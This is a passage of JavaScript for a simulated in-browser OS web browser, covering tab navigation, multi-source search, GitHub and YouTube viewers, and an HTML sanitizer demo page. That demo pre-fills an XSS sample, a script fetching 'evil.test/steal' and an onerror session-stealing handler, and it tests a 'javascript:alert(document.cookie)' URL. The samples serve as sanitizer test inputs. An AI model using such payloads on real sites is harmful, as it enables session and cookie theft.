      tab.icon = '⌂';
      tab.title = 'Start Page';
      tab.shieldStat = { blocked: false, text: '🛡 Shield Active · ' + shield.bytes + ' B · ' + policy.execUs + ' us' };
      tab.content = { kind: 'home' };
      renderBrowserWindow();
      return;
    }
    if (url === 'jot://shield') {
      tab.loading = false;
      tab.icon = '🛡';
      tab.title = 'Wasm Shield Lab';
      tab.shieldStat = { blocked: false, text: '🛡 JOT-WASM-CERT/1 · zero_alloc' };
      tab.content = { kind: 'shield_lab' };
      renderBrowserWindow();
      return;
    }
    if (url.startsWith('jot://vfs/') || url.startsWith('/home/')) {
      const vpath = url.startsWith('jot://vfs/') ? '/' + url.slice('jot://vfs/'.length).replace(/^\/+/, '') : url;
      const raw = vfsRead(vpath);
      tab.loading = false;
      if (raw === null) {
        tab.icon = '⚠';
        tab.title = 'Not found';
        tab.content = { kind: 'error', title: 'Local file not found', message: vpath };
      } else if (/\.html?$/i.test(vpath)) {
        const res = shield.sanitizeHtml(raw);
        tab.icon = '📄';
        tab.title = res.title || vpath.split('/').pop();
        tab.shieldStat = { blocked: false, text: '🛡 ' + res.scriptsStripped + ' scripts stripped · ' + res.execUs + ' us' };
        tab.content = { kind: tab.mode === 'live' ? 'local_live' : 'reader', url, vpath, rawHtml: raw, title: tab.title, text: cleanShieldMarkdown(res.cleanText), stats: res };
      } else {
        tab.icon = '▤';
        tab.title = vpath.split('/').pop();
        tab.shieldStat = { blocked: false, text: '🛡 Local VFS · ' + policy.execUs + ' us' };
        tab.content = { kind: 'reader', url, vpath, title: tab.title, text: raw, stats: { bytesIn: raw.length, bytesOut: raw.length, scriptsStripped: 0, embedsStripped: 0, handlersStripped: 0, tagsSeen: 0, execUs: policy.execUs } };
      }
      renderBrowserWindow();
      return;
    }
    if (url.startsWith('jot://search?q=')) {
      const q = decodeURIComponent(url.slice('jot://search?q='.length));
      const ql = q.toLowerCase();
      tab.icon = '🔍';
      tab.title = 'Search: ' + q;
      const lang = /[\u3040-\u30ff\u4e00-\u9faf]/.test(q) ? 'ja' : 'en';
      const cKey = lang + ':' + ql;
      const hitCache = webSearchCache.get(cKey);
      if (hitCache && (Date.now() - hitCache.ts) < 300000) {
        tab.loading = false;
        tab.shieldStat = { blocked: false, text: '🛡 BM25 Instant Cache · ' + hitCache.items.length + ' ranked · 0 scripts' };
        tab.content = { kind: 'search', query: q, lang, items: hitCache.items };
        renderBrowserWindow();
        return;
      }

      const tStart = performance.now();
      const rawDocs = [];
      for (const s of SITE_DIRECTORY) {
        if (s.keys.some(k => ql.includes(k) || k.includes(ql))) {
          rawDocs.push({ source: 'dir', badge: s.badge, tag: s.tag, title: s.title, desc: s.desc, url: s.url, mode: s.mode || '', extOnly: !!s.extOnly, authority: 6.0 });
        }
      }
      let remaining = 5;
      const pushAndRender = () => {
        if (tab.url !== url) return;
        const ranked = rankSearchResults(q, rawDocs);
        const ms = Math.round(performance.now() - tStart);
        tab.loading = remaining > 0;
        tab.shieldStat = { blocked: false, text: (remaining > 0 ? '⏳ ' : '🛡 ') + 'BM25 · ' + ranked.length + ' results · ' + ms + ' ms · 0 scripts' };
        tab.content = { kind: 'search', query: q, lang, items: ranked };
        if (remaining === 0 && ranked.length) webSearchCache.set(cKey, { ts: Date.now(), items: ranked });
        if (activeBrowserTabId === tab.id) renderBrowserWindow();
      };
      // Render directory / instant frame at 0 ms so user never sees a blank wait!
      pushAndRender();

      const runSrc = (promise, onData) => promise.then(d => { if (d) onData(d); }).catch(() => {}).finally(() => { remaining--; pushAndRender(); });

      // Stream each source progressively with tight AbortController timeouts (2.0-2.4s max!)
      runSrc(
        fetchWithTimeout('https://' + lang + '.wikipedia.org/w/api.php?action=query&list=search&srlimit=6&format=json&origin=*&srsearch=' + encodeURIComponent(q), 2200).then(r => r.ok ? r.json() : null),
        wikiRes => {
          if (wikiRes && wikiRes.query && Array.isArray(wikiRes.query.search)) {
            for (const w of wikiRes.query.search) {
              const snip = String(w.snippet || '').replace(/<[^>]+>/g, '').replace(/&quot;/g, '"').replace(/&amp;/g, '&');
              rawDocs.push({
                source: 'wiki', badge: 'wiki', tag: 'WIKIPEDIA', title: w.title,
                desc: snip ? (snip + '…') : 'Wikipedia article',
                url: 'https://' + lang + '.wikipedia.org/wiki/' + encodeURIComponent(w.title.replace(/ /g, '_')),
                mode: 'live', authority: 1.4,
              });
            }
          }
        }
      );
      runSrc(
        fetchWithTimeout('https://hn.algolia.com/api/v1/search?hitsPerPage=6&query=' + encodeURIComponent(q), 2000).then(r => r.ok ? r.json() : null),
        hnRes => {
          if (hnRes && Array.isArray(hnRes.hits)) {
            for (const h of hnRes.hits) {
              if (!h.url || !h.title) continue;
              const pts = h.points || 0;
              rawDocs.push({
                source: 'hn', badge: '', tag: 'WEB · ' + pts + ' PTS', title: h.title,
                desc: 'Web article · ' + pts + ' points · ' + (h.num_comments || 0) + ' comments',
                url: h.url, authority: Math.min(3.5, Math.log1p(pts) * 0.45),
              });
            }
          }
        }
      );
      runSrc(
        fetchWikidataOfficialSites(q, lang),
        wdOfficial => { for (const o of wdOfficial) rawDocs.push(o); }
      );
      runSrc(
        fetchWithTimeout('https://api.github.com/search/repositories?q=' + encodeURIComponent(q) + '&per_page=5', 2400).then(r => r.ok ? r.json() : null),
        ghRes => {
          if (ghRes && Array.isArray(ghRes.items)) {
            for (const repo of ghRes.items) {
              const stars = repo.stargazers_count || 0;
              rawDocs.push({
                source: 'github', badge: 'gh', tag: 'GITHUB ★' + stars, title: repo.full_name,
                desc: (repo.description || 'GitHub Repository') + (repo.language ? ' · ' + repo.language : ''),
                url: repo.html_url, mode: 'shield', authority: Math.min(4.2, Math.log1p(stars) * 0.35),
              });
            }
          }
        }
      );
      runSrc(
        fetchWithTimeout('https://api.duckduckgo.com/?q=' + encodeURIComponent(q) + '&format=json&no_html=1&skip_disambig=1', 1800).then(r => r.ok ? r.json() : null),
        ddgRes => {
          if (ddgRes && ddgRes.AbstractURL && ddgRes.AbstractText) {
            rawDocs.push({ source: 'ddg', badge: '', tag: 'INSTANT', title: ddgRes.Heading || q, desc: ddgRes.AbstractText.slice(0, 240), url: ddgRes.AbstractURL, authority: 2.5 });
          }
        }
      );
      return;
    }

    // Special rich handling for YouTube & GitHub regardless of Live/Shield toggle (avoids X-Frame-Options: DENY!)
    let uObj = null;
    try { uObj = new URL(url); } catch {}
    const ytId = extractYouTubeId(url);
    if (ytId) {
      const startSec = extractYouTubeStartSec(url);
      const meta = await resolveYouTubeMeta(ytId);
      const video = { id: ytId, title: (meta && meta.title) || ('YouTube · ' + ytId), author: (meta && meta.author) || 'YouTube', startSec };
      recordYtHistory(video);
      const related = await searchYouTubeVideos((meta && meta.title) ? meta.title.split(/\s+/).slice(0, 3).join(' ') : 'webassembly');
      tab.loading = false;
      tab.mode = 'live';
      tab.icon = '▶';
      tab.title = video.title;
      tab.shieldStat = { blocked: false, text: '▶ YouTube Player' + (startSec > 0 ? (' @' + startSec + 's') : '') + ' · URL verified' };
      tab.content = { kind: 'youtube_portal', url, activeVideo: video, activeCat: 'featured', query: '', videos: related };
      renderBrowserWindow();
      return;
    }
    if (uObj && (uObj.hostname === 'www.youtube.com' || uObj.hostname === 'youtube.com')) {
      const qParam = uObj.searchParams.get('search_query') || '';
      const videos = await searchYouTubeVideos(qParam || YT_CATEGORIES[0].q);
      tab.loading = false;
      tab.mode = 'shield';
      tab.icon = '▶';
      tab.title = qParam ? ('YouTube: ' + qParam) : 'YouTube';
      tab.shieldStat = { blocked: false, text: '▶ YouTube Hub · ' + videos.length + ' videos · 0 scripts' };
      tab.content = { kind: 'youtube_portal', url, activeVideo: null, activeCat: qParam ? '' : 'featured', query: qParam, videos };
      renderBrowserWindow();
      return;
    }

    // GitHub native API viewer (works cleanly despite GitHub X-Frame-Options: DENY!)
    if (uObj && uObj.hostname === 'github.com') {
      const segs = uObj.pathname.split('/').filter(Boolean);
      if (segs.length >= 2) {
        const owner = segs[0], repo = segs[1];
        const isBlob = segs[2] === 'blob' && segs.length >= 5;
        const isTree = segs[2] === 'tree' && segs.length >= 4;
        const branch = (isBlob || isTree) ? segs[3] : '';
        const subPath = (isBlob || isTree) ? segs.slice(4).join('/') : '';
        tab.mode = 'shield';
        try {
          if (isBlob) {
            const rawResp = await fetch('https://api.github.com/repos/' + owner + '/' + repo + '/contents/' + subPath + (branch ? ('?ref=' + encodeURIComponent(branch)) : ''), { headers: { Accept: 'application/vnd.github.raw+json' } });
            if (!rawResp.ok) throw new Error('GitHub HTTP ' + rawResp.status);
            const code = (await rawResp.text()).slice(0, 48000);
            tab.loading = false;
            tab.icon = '🐙';
            tab.title = subPath.split('/').pop() + ' · ' + repo;
            tab.shieldStat = { blocked: false, text: '🐙 GitHub File · 0 scripts · ' + policy.execUs + ' us' };
            tab.content = { kind: 'github_file', owner, repo, branch: branch || 'main', path: subPath, code, url };
            renderBrowserWindow();
            return;
          }
          const [meta, entries, rd] = await Promise.all([
            fetch('https://api.github.com/repos/' + owner + '/' + repo).then(r => r.ok ? r.json() : null),
            fetch('https://api.github.com/repos/' + owner + '/' + repo + '/contents/' + subPath + (branch ? ('?ref=' + encodeURIComponent(branch)) : '')).then(r => r.ok ? r.json() : []),
            subPath ? Promise.resolve('') : fetch('https://api.github.com/repos/' + owner + '/' + repo + '/readme', { headers: { Accept: 'application/vnd.github.raw+json' } }).then(r => r.ok ? r.text() : ''),
          ]);
          const defBranch = (meta && meta.default_branch) || branch || 'main';
          const list = Array.isArray(entries) ? entries.slice().sort((a, b) => (a.type === b.type ? a.name.localeCompare(b.name) : a.type === 'dir' ? -1 : 1)) : [];
          tab.loading = false;
          tab.icon = '🐙';
          tab.title = owner + '/' + repo + (subPath ? '/' + subPath : '');
          tab.shieldStat = { blocked: false, text: '🐙 GitHub Native Viewer · 0 scripts · ' + policy.execUs + ' us' };
          tab.content = { kind: 'github_repo', owner, repo, branch: defBranch, subPath, meta, entries: list, readme: (rd || '').slice(0, 24000), url };
          renderBrowserWindow();
          return;
        } catch (e) {
          tab.loading = false;
          tab.icon = '🐙';
          tab.title = owner + '/' + repo;
          tab.content = { kind: 'error', title: 'GitHub API limit or network error', message: e.message, fallbackUrl: url };
          renderBrowserWindow();
          return;
        }
      }
    }

    if (tab.mode === 'live') {
      tab.loading = false;
      tab.icon = '🌐';
      try { tab.title = uObj ? (uObj.hostname.includes('wikipedia') ? decodeURIComponent(uObj.pathname.replace(/^\/wiki\//, '')).replace(/_/g, ' ') : uObj.hostname) : url; } catch { tab.title = url; }
      tab.shieldStat = { blocked: false, text: '🌐 Live Frame · URL verified (' + policy.execUs + ' us)' };
      tab.content = { kind: 'live_iframe', url, externalUrl: url };
      renderBrowserWindow();
      return;
    }

    try {
      if (!uObj) throw new Error('Invalid URL');
      if (uObj.hostname === 'news.ycombinator.com') {
        const ids = await fetch('https://hacker-news.firebaseio.com/v0/topstories.json').then(r => r.json());
        const top = (Array.isArray(ids) ? ids.slice(0, 14) : []);
        const stories = await Promise.all(top.map(id => fetch('https://hacker-news.firebaseio.com/v0/item/' + id + '.json').then(r => r.json()).catch(() => null)));
        const items = stories.filter(Boolean).map(s => ({
          badge: '', tag: (s.score || 0) + ' PTS',
          title: s.title || '(untitled)',
          desc: 'by ' + (s.by || 'anon') + ' · ' + (s.descendants || 0) + ' comments',
          url: s.url || ('https://news.ycombinator.com/item?id=' + s.id),
        }));
        tab.loading = false;
        tab.icon = '📰';
        tab.title = 'Hacker News';
        tab.shieldStat = { blocked: false, text: '🛡 HN Live Feed · 0 scripts · ' + policy.execUs + ' us' };
        tab.content = { kind: 'feed', heading: 'Hacker News — Top Stories', sourceUrl: url, items };
        renderBrowserWindow();
        return;
      }
      const wikiM = uObj.hostname.match(/^([a-z-]+)\.wikipedia\.org$/i);
      if (wikiM && uObj.pathname.startsWith('/wiki/')) {
        const lang = wikiM[1], slug = uObj.pathname.slice('/wiki/'.length);
        const restUrl = 'https://' + lang + '.wikipedia.org/api/rest_v1/page/mobile-html/' + slug;
        let html = '';
        try {
          const r = await fetch(restUrl);
          if (r.ok) html = await r.text();
        } catch {}
        if (!html) {
          const sum = await fetch('https://' + lang + '.wikipedia.org/api/rest_v1/page/summary/' + slug).then(r => r.json());
          html = '<title>' + (sum.title || slug) + '</title><h1>' + (sum.title || slug) + '</h1><p>' + (sum.extract || '') + '</p>';
        }
        const res = shield.sanitizeHtml(html);
        tab.loading = false;
        tab.icon = '📖';
        tab.title = res.title || decodeURIComponent(slug).replace(/_/g, ' ');
        tab.shieldStat = { blocked: false, text: '🛡 ' + res.scriptsStripped + ' scr / ' + res.embedsStripped + ' emb stripped · ' + res.execUs + ' us' };
        tab.content = { kind: 'reader', url, title: tab.title, text: cleanShieldMarkdown(res.cleanText), stats: res };
        renderBrowserWindow();
        return;
      }
      const r = await fetch(url);
      if (!r.ok) throw new Error('HTTP ' + r.status);
      const rawHtml = await r.text();
      const res = shield.sanitizeHtml(rawHtml);
      tab.loading = false;
      tab.icon = '🛡';
      tab.title = res.title || uObj.hostname;
      tab.shieldStat = { blocked: false, text: '🛡 ' + res.scriptsStripped + ' scr / ' + res.handlersStripped + ' hnd stripped · ' + res.execUs + ' us' };
      tab.content = { kind: 'reader', url, title: tab.title, text: cleanShieldMarkdown(res.cleanText), stats: res };
      renderBrowserWindow();
    } catch (e) {
      tab.loading = false;
      tab.icon = '🌐';
      tab.title = url;
      tab.shieldStat = { blocked: false, text: '🛡 CORS restricted — use Live or ↗' };
      tab.content = { kind: 'cors_fallback', url, reason: e.message };
      renderBrowserWindow();
    }
  }

  function renderBrowserChrome() {
    const tabbar = $('br-tabbar');
    const tab = activeBrowserTab();
    if (tabbar) {
      const nodes = browserTabs.map(t => {
        const b = document.createElement('div');
        b.className = 'br-tab' + (t.id === activeBrowserTabId ? ' on' : '');
        const ic = document.createElement('span'); ic.textContent = t.loading ? '⏳' : t.icon;
        const tt = document.createElement('span'); tt.className = 'br-tab-t'; tt.textContent = t.title;
        const xb = document.createElement('button'); xb.type = 'button'; xb.className = 'br-tab-x'; xb.textContent = '×';
        xb.title = 'Close tab';
        xb.onclick = ev => {
          ev.stopPropagation();
          browserTabs = browserTabs.filter(x => x.id !== t.id);
          if (!browserTabs.length) {
            const nt = createBrowserTab('jot://home');
            navigateBrowserTab(nt, 'jot://home', true);
          } else if (activeBrowserTabId === t.id) {
            activeBrowserTabId = browserTabs[browserTabs.length - 1].id;
            renderBrowserWindow();
          } else {
            renderBrowserChrome();
          }
        };
        b.onclick = () => { activeBrowserTabId = t.id; renderBrowserWindow(); };
        b.append(ic, tt, xb);
        return b;
      });
      const addB = document.createElement('button');
      addB.type = 'button'; addB.className = 'br-tab-add'; addB.textContent = '+'; addB.title = 'New Tab';
      addB.onclick = () => {
        const nt = createBrowserTab('jot://home');
        navigateBrowserTab(nt, 'jot://home', true);
      };
      tabbar.replaceChildren(...nodes, addB);
    }
    if (!tab) return;
    if ($('br-url')) $('br-url').value = tab.url;
    if ($('br-back')) $('br-back').disabled = tab.histIdx <= 0;
    if ($('br-fwd')) $('br-fwd').disabled = tab.histIdx >= tab.history.length - 1;
    if ($('br-mode-shield')) $('br-mode-shield').classList.toggle('on', tab.mode === 'shield');
    if ($('br-mode-live')) $('br-mode-live').classList.toggle('on', tab.mode === 'live');
    const bmBtn = $('br-bm-add');
    if (bmBtn) bmBtn.classList.toggle('on', browserBookmarks.some(b => b.url === tab.url));
    const pill = $('br-shield-pill');
    if (pill) {
      pill.textContent = (tab.shieldStat && tab.shieldStat.text) || '🛡 Wasm Shield Ready';
      pill.classList.toggle('bad', !!(tab.shieldStat && tab.shieldStat.blocked));
    }
    const bmBar = $('br-bmarks');
    if (bmBar) {
      bmBar.replaceChildren(...browserBookmarks.map(bm => {
        const b = document.createElement('button');
        b.type = 'button'; b.className = 'br-bm';
        b.textContent = bm.title;
        b.title = bm.url;
        b.onclick = () => navigateBrowserTab(activeBrowserTab(), bm.url, true, bm.mode || '');
        return b;
      }));
    }
  }

  function renderBrowserWindow() {
    renderBrowserChrome();
    const view = $('br-view');
    const tab = activeBrowserTab();
    if (!view || !tab) return;
    const c = tab.content || { kind: 'home' };

    if (c.kind === 'home') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const hero = document.createElement('div');
      hero.className = 'br-hero';
      hero.innerHTML =
        '<div class="br-hero-title">🌐 jot Browser</div>' +
        '<div class="br-hero-sub">Every URL and reader page is screened by a formally verified pure-Wasm shield (<code>jot_browser_shield.wasm</code> · 0 scripts · 0 alloc · O(N) WCET).</div>';
      const sf = document.createElement('form');
      sf.className = 'br-search-box';
      sf.innerHTML = '<input type="text" placeholder="' + (osSettings.lang === 'ja' ? 'URL を入力、またはキーワード検索（日本語 / English）…' : 'Enter a URL or search keywords (English / 日本語)…') + '"><button type="submit" class="primary xs">Go</button>';
      sf.onsubmit = ev => { ev.preventDefault(); const v = sf.querySelector('input').value.trim(); if (v) navigateBrowserTab(tab, v, true); };
      hero.appendChild(sf);
      page.appendChild(hero);

      const dials = [
        ['📖 Wikipedia (WebAssembly)', 'Live Interactive View', osSettings.lang === 'ja' ? 'https://ja.wikipedia.org/wiki/WebAssembly' : 'https://en.wikipedia.org/wiki/WebAssembly', 'live'],
        ['▶ YouTube Player', 'Watch YouTube inside jot OS', 'https://www.youtube.com', 'shield'],
        ['🐙 GitHub: WebAssembly/spec', 'Native Repo, Files & README', 'https://github.com/WebAssembly/spec', 'shield'],
        ['📰 Hacker News Live', 'Zero-Script Top Stories', 'https://news.ycombinator.com', 'shield'],
        ['🗺 OpenStreetMap Live', 'Sandboxed Interactive Map', 'https://www.openstreetmap.org/export/embed.html?bbox=139.68%2C35.65%2C139.79%2C35.72&layer=mapnik', 'live'],
        ['🛡 Wasm Shield Lab', 'Live XSS & Script Neutralizer', 'jot://shield', 'shield'],
        ['📄 Local /home/demo.html', 'Preview Local VFS HTML', 'jot://vfs/home/Documents/demo.html', 'shield'],
      ];
      const grid = document.createElement('div');
      grid.className = 'br-dial';
      for (const [title, sub, u, m] of dials) {
        const card = document.createElement('button');
        card.type = 'button'; card.className = 'br-card';
        card.innerHTML = '<b></b><span></span>';
        card.querySelector('b').textContent = title;
        card.querySelector('span').textContent = sub;
        card.onclick = () => navigateBrowserTab(tab, u, true, m);
        grid.appendChild(card);
      }
      page.appendChild(grid);
      view.replaceChildren(page);
      return;
    }

    if (c.kind === 'shield_lab') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const defaultPayload =
        '<title>Untrusted Promo Page</title>\n' +
        '<h1>Special Offer</h1>\n' +
        '<script>alert("XSS attack!"); fetch("https://evil.test/steal");</script>\n' +
        '<iframe src="https://ads.doubleclick.net/track"></iframe>\n' +
        '<p>Hello &amp; welcome to <b>jot Browser</b>!</p>\n' +
        '<img src="x" onerror="stealSession()">\n' +
        '<ul><li>Scripts &amp; iframes stripped in Wasm</li><li>Zero heap allocation, formally verified</li></ul>';
      page.innerHTML =
        '<div class="hub-head"><div><b>🛡 Live Wasm Web Shield Lab (<code>jot_browser_shield.wasm</code>)</b><p class="dim xs-note">Paste any untrusted HTML or XSS payload below and run the 4-verified pure-Wasm sanitizer in real time.</p></div><div class="wasm-foot-btns"><button type="button" class="xs" id="br-lab-badurl">Test javascript: URL</button><button type="button" class="primary xs" id="br-lab-run">▶ Run Wasm Shield</button></div></div>' +
        '<textarea id="br-lab-in" class="br-lab-ta" spellcheck="false"></textarea>' +
        '<div id="br-lab-kpis" class="br-lab-kpis"></div>' +
        '<div id="br-lab-out" class="br-article"></div>';
      const ta = page.querySelector('#br-lab-in');
      ta.value = defaultPayload;
      const runLab = async () => {
        const sh = await ensureWebShield();
        const r = sh.sanitizeHtml(ta.value);
        const kpis = page.querySelector('#br-lab-kpis');
        const rows = [
          ['EXEC TIME', r.execUs + ' us'],
          ['SCRIPTS STRIPPED', String(r.scriptsStripped)],
          ['EMBEDS STRIPPED', String(r.embedsStripped)],
          ['HANDLERS / TRACKERS', String(r.handlersStripped)],
          ['TAGS PARSED', String(r.tagsSeen)],
          ['SIZE REDUCTION', r.bytesIn + ' → ' + r.bytesOut + ' B'],
        ];
        kpis.replaceChildren(...rows.map(([k, v]) => {
          const d = document.createElement('div');
          d.innerHTML = '<dt></dt><dd></dd>';
          d.querySelector('dt').textContent = k;
          d.querySelector('dd').textContent = v;
          return d;
        }));
        const out = page.querySelector('#br-lab-out');
        out.replaceChildren(renderSafeMarkdown((r.title ? '# ' + r.title + '\n\n' : '') + r.cleanText));
        tab.shieldStat = { blocked: false, text: '🛡 ' + r.scriptsStripped + ' scr / ' + r.embedsStripped + ' emb / ' + r.handlersStripped + ' hnd · ' + r.execUs + ' us' };
        renderBrowserChrome();
      };
      page.querySelector('#br-lab-run').onclick = runLab;
      page.querySelector('#br-lab-badurl').onclick = () => navigateBrowserTab(tab, 'javascript:alert(document.cookie)', true);
      view.replaceChildren(page);
      runLab();
      return;
    }

    if (c.kind === 'blocked') {
      const box = document.createElement('div');
      box.className = 'br-blocked';
      box.innerHTML = '<h2>🛑 Navigation Blocked by jot_browser_shield.wasm</h2><p></p><div class="dim xs-note"></div><div class="wasm-foot-btns"><button type="button" class="primary xs" id="br-blk-home">Return to Start Page</button></div>';
      box.querySelector('p').textContent = c.policy.reason;
      box.querySelector('.xs-note').textContent = 'Blocked URL: ' + c.url + ' · Verdict: ' + c.policy.kind + ' (' + c.policy.execUs + ' us · JOT-WASM-CERT/1)';
      box.querySelector('#br-blk-home').onclick = () => navigateBrowserTab(tab, 'jot://home', true);
      view.replaceChildren(box);
      return;
    }

    if (c.kind === 'live_iframe' || c.kind === 'local_live') {
      const bar = document.createElement('div');
      bar.className = 'br-live-bar';
      bar.innerHTML = '<span>🌐 Live Sandboxed View (URL verified by Wasm)</span><div class="wasm-foot-btns"><button type="button" class="xs" id="br-to-shield">🛡 Shield Reader</button><a class="os-btn-link xs" id="br-ext-a" target="_blank" rel="noopener noreferrer">↗ Open External</a></div>';
      bar.querySelector('#br-to-shield').onclick = () => navigateBrowserTab(tab, c.externalUrl || c.url, false, 'shield');
      const a = bar.querySelector('#br-ext-a');
      if (c.kind === 'live_iframe') a.href = c.externalUrl || c.url; else a.hidden = true;
      const ifr = document.createElement('iframe');
      ifr.className = 'br-iframe';
      ifr.setAttribute('sandbox', 'allow-scripts allow-same-origin allow-forms allow-popups allow-presentation');
      ifr.setAttribute('allow', 'accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; fullscreen');
      ifr.setAttribute('referrerpolicy', 'strict-origin-when-cross-origin');
      if (c.kind === 'local_live') ifr.srcdoc = c.rawHtml || '';
      else ifr.src = c.url;
      view.replaceChildren(bar, ifr);
      return;
    }

    if (c.kind === 'youtube_portal') {
      const page = document.createElement('div');
      page.className = 'br-page';

      // Top YouTube bar (search keywords OR paste any YouTube URL/ID + optional API key)
      const top = document.createElement('div');
      top.className = 'br-yt-box';
      top.innerHTML =
        '<div class="br-yt-bar">' +
          '<span class="br-yt-brand">▶ YouTube</span>' +
          '<form class="br-search-box" id="br-yt-form"><input id="br-yt-in" type="text" placeholder="' + (osSettings.lang === 'ja' ? '日本語・英語で動画を検索（例: マリオ, ピアノ, game engine）または URL / Video ID…' : 'Search YouTube videos (e.g. synthwave, game engine, wasm) or paste a URL / Video ID…') + '"><button type="submit" class="primary xs">Search / Play</button></form>' +
          '<button type="button" class="ghost xs" id="br-yt-key-btn" title="Optional YouTube Data API v3 key for full search">🔑 API Key</button>' +
          '<a class="xs" href="https://www.youtube.com" target="_blank" rel="noopener noreferrer">↗ YouTube.com</a>' +
        '</div>' +
        '<div class="br-yt-keybox" id="br-yt-keybox" hidden>' +
          '<span class="dim xs-note">Optional YouTube Data API v3 key (sessionStorage only):</span>' +
          '<input id="br-yt-key-in" type="password" placeholder="AIza…">' +
          '<button type="button" class="primary xs" id="br-yt-key-save">Save</button>' +
          '<button type="button" class="ghost xs" id="br-yt-key-clr">Clear</button>' +
        '</div>' +
        '<div class="br-yt-tabs" id="br-yt-tabs"></div>';
      const ytIn = top.querySelector('#br-yt-in');
      ytIn.value = c.query || '';
      const keyBox = top.querySelector('#br-yt-keybox');
      top.querySelector('#br-yt-key-btn').onclick = () => { keyBox.hidden = !keyBox.hidden; };
      top.querySelector('#br-yt-key-save').onclick = () => {
        const k = top.querySelector('#br-yt-key-in').value.trim();
        try { if (k) sessionStorage.setItem('jot_os_yt_api_key', k); } catch {}
        keyBox.hidden = true;
        notify('Saved YouTube API key (session only)', 'ok');
      };
      top.querySelector('#br-yt-key-clr').onclick = () => {
        try { sessionStorage.removeItem('jot_os_yt_api_key'); } catch {}
        top.querySelector('#br-yt-key-in').value = '';
        keyBox.hidden = true;
        notify('Cleared YouTube API key', '');
      };
      const playVideoInHub = async (vid, fallbackTitle = '', fallbackAuthor = '', startSec = 0) => {
        const vObj = { id: vid, title: fallbackTitle || ('YouTube · ' + vid), author: fallbackAuthor || 'YouTube', startSec };
        c.activeVideo = vObj;
        tab.title = vObj.title;
        tab.url = 'https://www.youtube.com/watch?v=' + vid + (startSec > 0 ? ('&t=' + startSec + 's') : '');
        tab.shieldStat = { blocked: false, text: '▶ Playing ' + vid + ' · URL verified' };
        recordYtHistory(vObj);
        renderBrowserWindow();
        const meta = await resolveYouTubeMeta(vid);
        if (meta && c.activeVideo && c.activeVideo.id === vid) {
          c.activeVideo.title = meta.title;
          c.activeVideo.author = meta.author;
          tab.title = meta.title;
          recordYtHistory(c.activeVideo);
          const tEl = view.querySelector('#br-yt-now-title');
          const aEl = view.querySelector('#br-yt-now-author');
          if (tEl) tEl.textContent = meta.title;
          if (aEl) aEl.textContent = meta.author;
          renderBrowserChrome();
        }
      };

      top.querySelector('#br-yt-form').onsubmit = async ev => {
        ev.preventDefault();
        const raw = ytIn.value.trim();
        if (!raw) return;
        const directId = extractYouTubeId(raw) || (/^[a-zA-Z0-9_-]{11}$/.test(raw) ? raw : '');
        if (directId) {
          playVideoInHub(directId, '', '', extractYouTubeStartSec(raw));
          return;
        }
        c.query = raw;
        c.activeCat = '';
        tab.loading = true;
        renderBrowserChrome();
        c.videos = await searchYouTubeVideos(raw);
        tab.loading = false;
        tab.title = 'YouTube: ' + raw;
        tab.shieldStat = { blocked: false, text: '▶ YouTube · ' + c.videos.length + ' videos · 0 scripts' };
        renderBrowserWindow();
      };

      const tabsEl = top.querySelector('#br-yt-tabs');
      tabsEl.replaceChildren(...YT_CATEGORIES.map(cat => {
        const b = document.createElement('button');
        b.type = 'button';
        b.className = 'br-yt-tab' + (c.activeCat === cat.id ? ' on' : '');
        b.textContent = cat.label;
        b.onclick = async () => {
          c.activeCat = cat.id;
          c.query = '';
          if (cat.id === 'history') { c.videos = ytHistory.slice(); renderBrowserWindow(); return; }
          if (cat.id === 'saved') { c.videos = ytSaved.slice(); renderBrowserWindow(); return; }
          tab.loading = true; renderBrowserChrome();
          c.videos = await searchYouTubeVideos(cat.q);
          tab.loading = false;
          tab.shieldStat = { blocked: false, text: '▶ YouTube · ' + cat.label + ' (' + c.videos.length + ')' };
          renderBrowserWindow();
        };
        return b;
      }));
      page.appendChild(top);

      // Active Inline Widescreen Player Stage
      if (c.activeVideo && c.activeVideo.id) {
        const v = c.activeVideo;
        const stage = document.createElement('div');
        stage.className = 'br-yt-stage';
        const ifr = document.createElement('iframe');
        ifr.className = 'br-yt-player';
        ifr.src = 'https://www.youtube-nocookie.com/embed/' + encodeURIComponent(v.id) + '?rel=0' + (v.startSec > 0 ? ('&start=' + v.startSec) : '');
        ifr.setAttribute('sandbox', 'allow-scripts allow-same-origin allow-forms allow-popups allow-presentation');
        ifr.setAttribute('allow', 'accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; fullscreen');
        ifr.setAttribute('allowfullscreen', '');
        ifr.setAttribute('referrerpolicy', 'strict-origin-when-cross-origin');
        const metaBar = document.createElement('div');
        metaBar.className = 'br-yt-meta';
        const isSaved = ytSaved.some(s => s.id === v.id);
        metaBar.innerHTML =
          '<div><b id="br-yt-now-title"></b><div class="dim xs-note" id="br-yt-now-author"></div></div>' +
          '<div class="wasm-foot-btns">' +
            '<button type="button" class="xs" id="br-yt-save-btn"></button>' +
            '<a class="xs" target="_blank" rel="noopener noreferrer" id="br-yt-watch-ext">↗ Watch on YouTube</a>' +
          '</div>';
        metaBar.querySelector('#br-yt-now-title').textContent = v.title;
        metaBar.querySelector('#br-yt-now-author').textContent = v.author || 'YouTube';
        metaBar.querySelector('#br-yt-watch-ext').href = 'https://www.youtube.com/watch?v=' + encodeURIComponent(v.id);
        const sb = metaBar.querySelector('#br-yt-save-btn');
        sb.textContent = isSaved ? '★ Saved' : '☆ Save';
        sb.onclick = () => {
          const idx = ytSaved.findIndex(s => s.id === v.id);
          if (idx >= 0) { ytSaved.splice(idx, 1); notify('Removed from Saved Videos', ''); }
          else { ytSaved.unshift({ id: v.id, title: v.title, author: v.author || 'YouTube' }); notify('★ Saved video to Vault', 'ok'); }
          if (lastVaultInfo.verified) saveVault(true).catch(() => {});
          renderBrowserWindow();
        };
        stage.append(ifr, metaBar);
        page.appendChild(stage);
      }

      // 16:9 Thumbnail Grid
      const grid = document.createElement('div');
      grid.className = 'br-yt-grid';
      const vids = Array.isArray(c.videos) ? c.videos : [];
      for (const v of vids) {
        const card = document.createElement('button');
        card.type = 'button';
        card.className = 'br-yt-card' + (c.activeVideo && c.activeVideo.id === v.id ? ' playing' : '');
        card.innerHTML =
          '<div class="br-yt-thumb-wrap"><img class="br-yt-thumb" loading="lazy" alt=""><span class="br-yt-play-badge"></span></div>' +
          '<div class="br-yt-info"><div class="br-yt-title"></div><div class="br-yt-sub"></div></div>';
        const img = card.querySelector('.br-yt-thumb');
